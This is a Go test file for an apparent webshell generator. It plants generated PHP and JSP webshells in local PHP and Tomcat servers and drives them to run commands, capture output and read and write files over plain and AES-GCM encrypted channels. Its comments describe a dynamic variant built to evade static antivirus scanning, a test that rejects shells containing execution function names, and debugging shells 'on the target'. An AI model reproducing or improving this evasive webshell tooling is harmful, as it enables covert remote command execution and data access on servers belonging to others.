package shellgen

// 加密马端到端互通测试：Go 生成器 → 真 PHP 跑这份马 → Go 驱动通信。
//
// 为什么不 mock：加密马的协议包括 AES-GCM 模式协商、随机填充帧、base64 密钥、
// JSON 字段语义，任何一环理解偏差都只会在真 PHP 上暴露。mock 只能验证
// 「我的客户端符合我的理解」，验证不了互通。

import (
	"context"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/chu0119/pojun/shellgen/enc"
)

func freePort(t *testing.T) int {
	t.Helper()
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer l.Close()
	return l.Addr().(*net.TCPAddr).Port
}

// lockedBuilder 是并发安全的 strings.Builder。
// 子进程的 stdout/stderr 由 exec 的 goroutine 写，测试主 goroutine 会在失败时
// 读日志；裸 Builder 在这种时序下是数据竞争，-race 会直接报。
type lockedBuilder struct {
	mu sync.Mutex
	b  strings.Builder
}

func (l *lockedBuilder) Write(p []byte) (int, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.Write(p)
}

func (l *lockedBuilder) String() string {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.String()
}

// TestEncPHPInterop 真 PHP 互通：探针、命令执行、文件写入与回读。
func TestEncPHPInterop(t *testing.T) {
	phpPath, err := exec.LookPath("php")
	if err != nil {
		t.Skip("需要 php")
	}
	g, err := GenerateEnc("php", true)
	if err != nil {
		t.Fatalf("生成失败: %v", err)
	}
	if g.KeyB64 == "" || g.Content == "" {
		t.Fatal("生成物缺密钥或马体")
	}
	dir := t.TempDir()
	shellPath := filepath.Join(dir, "shell.php")
	if err := os.WriteFile(shellPath, []byte(g.Content), 0o644); err != nil {
		t.Fatal(err)
	}
	port := freePort(t)
	cmd := exec.Command(phpPath, "-S", fmt.Sprintf("127.0.0.1:%d", port), "-t", dir)
	cmd.Stdout, cmd.Stderr = nil, nil
	if err := cmd.Start(); err != nil {
		t.Fatalf("启动 php -S 失败: %v", err)
	}
	defer func() { _ = cmd.Process.Kill() }()
	// 等端口就绪
	url := fmt.Sprintf("http://127.0.0.1:%d/shell.php", port)
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		if c, err := net.DialTimeout("tcp", fmt.Sprintf("127.0.0.1:%d", port), 200*time.Millisecond); err == nil {
			c.Close()
			break
		}
		time.Sleep(100 * time.Millisecond)
	}

	c := &enc.Client{URL: url, KeyB64: g.KeyB64}
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	mode, err := c.Probe(ctx)
	if err != nil {
		t.Fatalf("探针失败: %v", err)
	}
	t.Logf("协商模式: %s", mode)

	out, err := c.RunShell(ctx, "id -u")
	if err != nil {
		t.Fatalf("执行失败: %v", err)
	}
	if strings.TrimSpace(out) == "" {
		t.Fatal("id -u 输出为空")
	}
	t.Logf("id -u → %q", strings.TrimSpace(out))

	// 命令带复杂引号，验证 base64 传参不被转义破坏
	out2, err := c.RunShell(ctx, `echo "a b" && printf '%s\n' 'x"y'`)
	if err != nil {
		t.Fatalf("复杂引号命令失败: %v", err)
	}
	if !strings.Contains(out2, "a b") || !strings.Contains(out2, `x"y`) {
		t.Fatalf("复杂引号输出不符: %q", out2)
	}

	// 文件写 + 回读（二进制安全）
	xPath := filepath.Join(dir, "x.bin")
	payload := []byte("hello-pojun\x00\x01\x02binary")
	if err := c.WriteFile(ctx, xPath, payload, false); err != nil {
		t.Fatalf("写入失败: %v", err)
	}
	got, err := c.ReadFile(ctx, xPath)
	if err != nil {
		t.Fatalf("读取失败: %v", err)
	}
	if string(got) != string(payload) {
		t.Fatalf("回读不一致: got=%q want=%q", string(got), string(payload))
	}

	// 追加写
	if err := c.WriteFile(ctx, xPath, []byte("+tail"), true); err != nil {
		t.Fatalf("追加失败: %v", err)
	}
	got2, err := c.ReadFile(ctx, xPath)
	if err != nil {
		t.Fatalf("追加后读取失败: %v", err)
	}
	if !strings.HasSuffix(string(got2), "+tail") {
		t.Fatalf("追加内容缺失: %q", string(got2))
	}
}

// TestPlainPHPVariants 明文马：每种变体的语法在真 PHP 上都能过 lint，
// 且参数名确实写进了马体。
func TestPlainPHPVariants(t *testing.T) {
	phpPath, err := exec.LookPath("php")
	if err != nil {
		t.Skip("需要 php")
	}
	for _, v := range phpVariants {
		t.Run(v, func(t *testing.T) {
			g, err := GeneratePlain("php", v, false, true)
			if err != nil {
				t.Fatalf("生成失败: %v", err)
			}
			f := filepath.Join(t.TempDir(), "m.php")
			if err := os.WriteFile(f, []byte(g.Content), 0o644); err != nil {
				t.Fatal(err)
			}
			out, err := exec.Command(phpPath, "-l", f).CombinedOutput()
			if err != nil {
				t.Fatalf("语法检查失败: %v\n%s", err, out)
			}
			if !strings.Contains(g.Content, g.Param) {
				t.Fatalf("参数名 %q 未出现在马体里", g.Param)
			}
		})
	}
}

// TestPlainPHPExecutes 明文马真执行：用 php -S 跑一份 system 变体，
// 模拟 {cmd} 模板替换后 POST。
func TestPlainPHPExecutes(t *testing.T) {
	phpPath, err := exec.LookPath("php")
	if err != nil {
		t.Skip("需要 php")
	}
	g, err := GeneratePlain("php", "system", false, true)
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "m.php"), []byte(g.Content), 0o644); err != nil {
		t.Fatal(err)
	}
	port := freePort(t)
	cmd := exec.Command(phpPath, "-S", fmt.Sprintf("127.0.0.1:%d", port), "-t", dir)
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = cmd.Process.Kill() }()
	time.Sleep(700 * time.Millisecond)
	url := fmt.Sprintf("http://127.0.0.1:%d/m.php", port)

	body := g.Param + "=" + "id -u"
	resp, err := http.Post(url, "application/x-www-form-urlencoded", strings.NewReader(body))
	if err != nil {
		t.Fatalf("请求失败: %v", err)
	}
	defer resp.Body.Close()
	buf := new(strings.Builder)
	if _, err := io.Copy(buf, resp.Body); err != nil {
		t.Fatal(err)
	}
	if strings.TrimSpace(buf.String()) == "" {
		t.Fatalf("明文马无输出，响应码 %d", resp.StatusCode)
	}
	t.Logf("明文马输出: %q", strings.TrimSpace(buf.String()))
}

// TestPlainPHPDualParam 双参数动态马真执行：函数名与命令都从请求参数取，
// 马体里不含任何执行函数字面量。这是过静态查杀的核心形态，必须真跑验证
// ——拼接顺序、base64 解码位置、参数提取口径错一个字节就哑火。
func TestPlainPHPDualParam(t *testing.T) {
	phpPath, err := exec.LookPath("php")
	if err != nil {
		t.Skip("需要 php")
	}
	re := regexp.MustCompile(`body_template":"([A-Za-z0-9]+)=system&([A-Za-z0-9]+)=\{`)
	for _, variant := range []string{"dynamic", "callback"} {
		t.Run(variant, func(t *testing.T) {
			g, err := GeneratePlain("php", variant, false, true)
			if err != nil {
				t.Fatalf("生成失败: %v", err)
			}
			// 马体里不允许出现执行函数名，否则等于白做混淆。
			for _, bad := range []string{"system", "passthru", "shell_exec", "proc_open"} {
				if strings.Contains(g.Content, bad) {
					t.Fatalf("马体含执行函数字面量 %q: %s", bad, g.Content)
				}
			}
			m := re.FindStringSubmatch(g.Register)
			if len(m) != 3 {
				t.Fatalf("无法从 register 解析双参数名: %s", g.Register)
			}
			fp, ap := m[1], m[2]

			dir := t.TempDir()
			if err := os.WriteFile(filepath.Join(dir, "d.php"), []byte(g.Content), 0o644); err != nil {
				t.Fatal(err)
			}
			port := freePort(t)
			cmd := exec.Command(phpPath, "-S", fmt.Sprintf("127.0.0.1:%d", port), "-t", dir)
			if err := cmd.Start(); err != nil {
				t.Fatal(err)
			}
			defer func() { _ = cmd.Process.Kill() }()
			time.Sleep(700 * time.Millisecond)

			body := fp + "=system&" + ap + "=" + url.QueryEscape("id -u")
			resp, err := http.Post(fmt.Sprintf("http://127.0.0.1:%d/d.php", port),
				"application/x-www-form-urlencoded", strings.NewReader(body))
			if err != nil {
				t.Fatalf("请求失败: %v", err)
			}
			defer resp.Body.Close()
			out, _ := io.ReadAll(resp.Body)
			got := strings.TrimSpace(string(out))
			if got == "" {
				t.Fatalf("%s 无输出（函数名参数 %s，命令参数 %s）", variant, fp, ap)
			}
			if _, err := strconv.Atoi(got); err != nil {
				t.Fatalf("%s 输出不是 uid: %q", variant, got)
			}
			t.Logf("%s → id -u = %q", variant, got)
		})
	}
}

// TestPlainPHPAllVariantsExecute 七个直接调用变体全部真执行一遍。
// php -l 只能证明语法对，证明不了 popen 的死循环、proc_open 的管道方向、
// exec 的 $output 参数顺序这些运行时细节。这些细节错了，马就是「能上传、
// 能访问、就是没输出」，在目标上排查成本极高。
func TestPlainPHPAllVariantsExecute(t *testing.T) {
	phpPath, err := exec.LookPath("php")
	if err != nil {
		t.Skip("需要 php")
	}
	dir := t.TempDir()
	port := freePort(t)
	srv := exec.Command(phpPath, "-S", fmt.Sprintf("127.0.0.1:%d", port), "-t", dir)
	if err := srv.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = srv.Process.Kill() }()
	time.Sleep(700 * time.Millisecond)

	for _, v := range []string{"system", "exec", "shell_exec", "passthru", "popen", "proc_open", "backtick"} {
		t.Run(v, func(t *testing.T) {
			g, err := GeneratePlain("php", v, false, true)
			if err != nil {
				t.Fatalf("生成失败: %v", err)
			}
			name := v + ".php"
			if err := os.WriteFile(filepath.Join(dir, name), []byte(g.Content), 0o644); err != nil {
				t.Fatal(err)
			}
			body := g.Param + "=" + url.QueryEscape("id -u")
			resp, err := http.Post(fmt.Sprintf("http://127.0.0.1:%d/%s", port, name),
				"application/x-www-form-urlencoded", strings.NewReader(body))
			if err != nil {
				t.Fatalf("请求失败: %v", err)
			}
			defer resp.Body.Close()
			out, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
			got := strings.TrimSpace(string(out))
			if got == "" {
				t.Fatalf("%s 无输出，响应码 %d", v, resp.StatusCode)
			}
			if _, err := strconv.Atoi(got); err != nil {
				t.Fatalf("%s 输出不是 uid: %q", v, got)
			}
			t.Logf("%s → id -u = %q", v, got)
		})
	}
}

// startTomcat 起一个 Tomcat 9 embed 指向 docBase，返回 baseURL 与容器日志。
// JSP 不是解释执行，是 Jasper 把 scriptlet 拼进 _jspService 再交给 javac；
// 变量作用域、catch 类型、import 是否齐全只有真容器能暴露。
func startTomcat(t *testing.T, docBase string) (string, *lockedBuilder) {
	t.Helper()
	javaPath, err := exec.LookPath("java")
	if err != nil {
		t.Skip("需要 java")
	}
	javacPath, err := exec.LookPath("javac")
	if err != nil {
		t.Skip("需要 javac")
	}
	home, _ := os.UserHomeDir()
	jars, _ := filepath.Glob(filepath.Join(home, "tomcat-embed", "lib", "*.jar"))
	if len(jars) < 4 {
		t.Skip("缺少 tomcat embed jar，先跑 tmpgen/dl-tomcat.sh")
	}
	cp := strings.Join(jars, string(os.PathListSeparator))

	classesDir := filepath.Join(home, "tomcat-embed", "classes")
	if err := os.MkdirAll(classesDir, 0o755); err != nil {
		t.Fatal(err)
	}
	runnerCls := filepath.Join(classesDir, "JspRunner.class")
	if _, serr := os.Stat(runnerCls); serr != nil {
		out, cerr := exec.Command(javacPath, "-cp", cp, "-d", classesDir,
			filepath.Join("testdata", "jsprun", "JspRunner.java")).CombinedOutput()
		if cerr != nil {
			t.Fatalf("javac JspRunner 失败: %v\n%s", cerr, out)
		}
	}

	port := freePort(t)
	cmd := exec.Command(javaPath, "-cp", classesDir+string(os.PathListSeparator)+cp,
		"JspRunner", fmt.Sprint(port), docBase)
	logBuf := new(lockedBuilder)
	cmd.Stdout, cmd.Stderr = logBuf, logBuf
	if err := cmd.Start(); err != nil {
		t.Fatalf("启动 Tomcat 失败: %v", err)
	}
	t.Cleanup(func() { _ = cmd.Process.Kill() })

	addr := fmt.Sprintf("127.0.0.1:%d", port)
	deadline := time.Now().Add(30 * time.Second)
	for time.Now().Before(deadline) {
		if c, derr := net.DialTimeout("tcp", addr, 200*time.Millisecond); derr == nil {
			c.Close()
			break
		}
		time.Sleep(150 * time.Millisecond)
	}
	return "http://" + addr, logBuf
}

// newJSPDocBase 建一个最小 webapp 目录，把马写进去。
func newJSPDocBase(t *testing.T, filename, content string) string {
	t.Helper()
	docBase := t.TempDir()
	if err := os.MkdirAll(filepath.Join(docBase, "WEB-INF"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(docBase, "WEB-INF", "web.xml"),
		[]byte(`<?xml version="1.0" encoding="UTF-8"?><web-app xmlns="http://java.sun.com/xml/ns/javaee" version="2.5"/>`), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(docBase, filename), []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	return docBase
}

// TestPlainJSPExecutes JSP 明文马真容器执行。
// 模板改成 ProcessBuilder + redirectErrorStream + 按字节整段写回，
// 这里验证：单行输出、stderr 合并、多行不丢换行。
func TestPlainJSPExecutes(t *testing.T) {
	g, err := GeneratePlain("jsp", "", false, true)
	if err != nil {
		t.Fatalf("生成失败: %v", err)
	}
	docBase := newJSPDocBase(t, g.Filename, g.Content)
	base, logBuf := startTomcat(t, docBase)
	shellURL := base + "/" + g.Filename

	// 首次请求触发 Jasper 编译，结果不重要，等编译产物落盘。
	_, _ = http.Get(shellURL)
	time.Sleep(1500 * time.Millisecond)

	post := func(cmd string) string {
		body := g.Param + "=" + url.QueryEscape(cmd)
		var last string
		for i := 0; i < 8; i++ {
			resp, perr := http.Post(shellURL, "application/x-www-form-urlencoded", strings.NewReader(body))
			if perr == nil {
				out, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
				resp.Body.Close()
				last = string(out)
				if strings.TrimSpace(last) != "" {
					return last
				}
			}
			time.Sleep(800 * time.Millisecond)
		}
		t.Fatalf("命令 %q 无输出。Tomcat 日志尾部:\n%s", cmd, tailStr(logBuf.String(), 2000))
		return last
	}

	uid := strings.TrimSpace(post("id -u"))
	if _, err := strconv.Atoi(uid); err != nil {
		t.Fatalf("id -u 输出不是 uid: %q", uid)
	}
	t.Logf("jsp 明文马 id -u → %q", uid)

	// stderr 必须合并进来：Runtime.exec 时代这是最常丢的东西。
	errOut := post("ls /definitely-not-exist-pojun")
	if !strings.Contains(errOut, "No such file") && !strings.Contains(errOut, "不存在") {
		t.Fatalf("stderr 未合并进输出: %q", errOut)
	}
	t.Logf("stderr 合并验证: %q", strings.TrimSpace(errOut))

	// 多行输出不能被压平
	multi := post("printf 'a\\nb\\nc\\n'")
	if strings.Count(multi, "\n") < 2 || !strings.Contains(multi, "c") {
		t.Fatalf("多行输出被压平: %q", multi)
	}
	t.Logf("多行输出验证: %q", multi)
}

// TestEncJSPInterop 真 Tomcat 互通：生成 jspenc → 放进 Tomcat 9 embed →
// Jasper 现场编译 → 驱动探针、执行、文件读写。
//
// 为什么非要用真容器：JSP 不是解释执行，是容器把 scriptlet 拼进 _jspService
// 再交给 javac 编译。变量作用域、catch 类型、import 是否齐全，只有在 Jasper
// 手里才会暴露——和 ymh 那版「写了但从没跑过」的 PHP 模板是同一类坑。
//
// 依赖 ~/tomcat-embed/lib 下四个 jar，见 tmpgen/dl-tomcat.sh。
func TestEncJSPInterop(t *testing.T) {
	g, err := GenerateEnc("jsp", false)
	if err != nil {
		t.Fatalf("生成 jspenc 失败: %v", err)
	}
	docBase := newJSPDocBase(t, g.Filename, g.Content)
	base, logBuf := startTomcat(t, docBase)
	url := base + "/" + g.Filename
	ctx, cancel := context.WithTimeout(context.Background(), 120*time.Second)
	defer cancel()

	// 首次请求触发 Jasper 编译。编译期返回 500 或空体都正常，不是错误，
	// 所以这里只做预热，不看结果，等编译产物落盘后再正式探针。
	_, _ = http.Get(url)
	time.Sleep(1500 * time.Millisecond)

	cl := &enc.Client{URL: url, KeyB64: g.KeyB64, Lang: "jsp"}
	var mode string
	for i := 0; i < 10; i++ {
		mode, err = cl.Probe(ctx)
		if err == nil {
			break
		}
		time.Sleep(1200 * time.Millisecond)
	}
	if err != nil {
		t.Fatalf("探针失败: %v\nTomcat 日志:\n%s", err, tailStr(logBuf.String(), 3000))
	}
	t.Logf("jspenc 协商模式: %s", mode)

	uid, err := cl.RunShell(ctx, "id -u")
	if err != nil {
		t.Fatalf("执行 id -u 失败: %v", err)
	}
	if strings.TrimSpace(uid) == "" {
		t.Fatal("id -u 无输出")
	}
	t.Logf("id -u → %q", strings.TrimSpace(uid))

	// 复杂引号：验证 base64 传参与 sh -c 的组合没有被二次转义。
	quoteCmd := `printf '%s' "a'b\"c$HOME" | wc -c`
	qout, err := cl.RunShell(ctx, quoteCmd)
	if err != nil {
		t.Fatalf("引号命令失败: %v", err)
	}
	if strings.TrimSpace(qout) == "" {
		t.Fatal("引号命令无输出")
	}
	t.Logf("引号命令 → %q", strings.TrimSpace(qout))

	// 以 # 开头的命令：哨兵必须是换行分隔，否则 # 会把结尾哨兵一起注释掉，
	// 表现为「命令执行了但哨兵永远不命中」。空输出才是正确结果。
	if cout, cerr := cl.RunShell(ctx, "# leading comment"); cerr != nil {
		t.Fatalf("注释开头的命令不应失败（哨兵被 # 吃掉？）: %v", cerr)
	} else {
		t.Logf("注释命令 → %q（空输出是正确结果）", cout)
	}

	// 原生 op=read / write（JSP 与 PHP 协议同构，字段语义一致）。
	tmpFile := filepath.Join(docBase, "rt.bin")
	payload := []byte{0x00, 0x01, 0xfe, 0xff, 'A', '\n'}
	if err := cl.WriteFile(ctx, tmpFile, payload, false); err != nil {
		t.Fatalf("WriteFile 失败: %v", err)
	}
	back, err := cl.ReadFile(ctx, tmpFile)
	if err != nil {
		t.Fatalf("ReadFile 失败: %v", err)
	}
	if string(back) != string(payload) {
		t.Fatalf("二进制回读不一致: 写 %v 读 %v", payload, back)
	}
	t.Logf("二进制写入回读一致: %d 字节", len(back))
}

func tailStr(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[len(s)-n:]
}
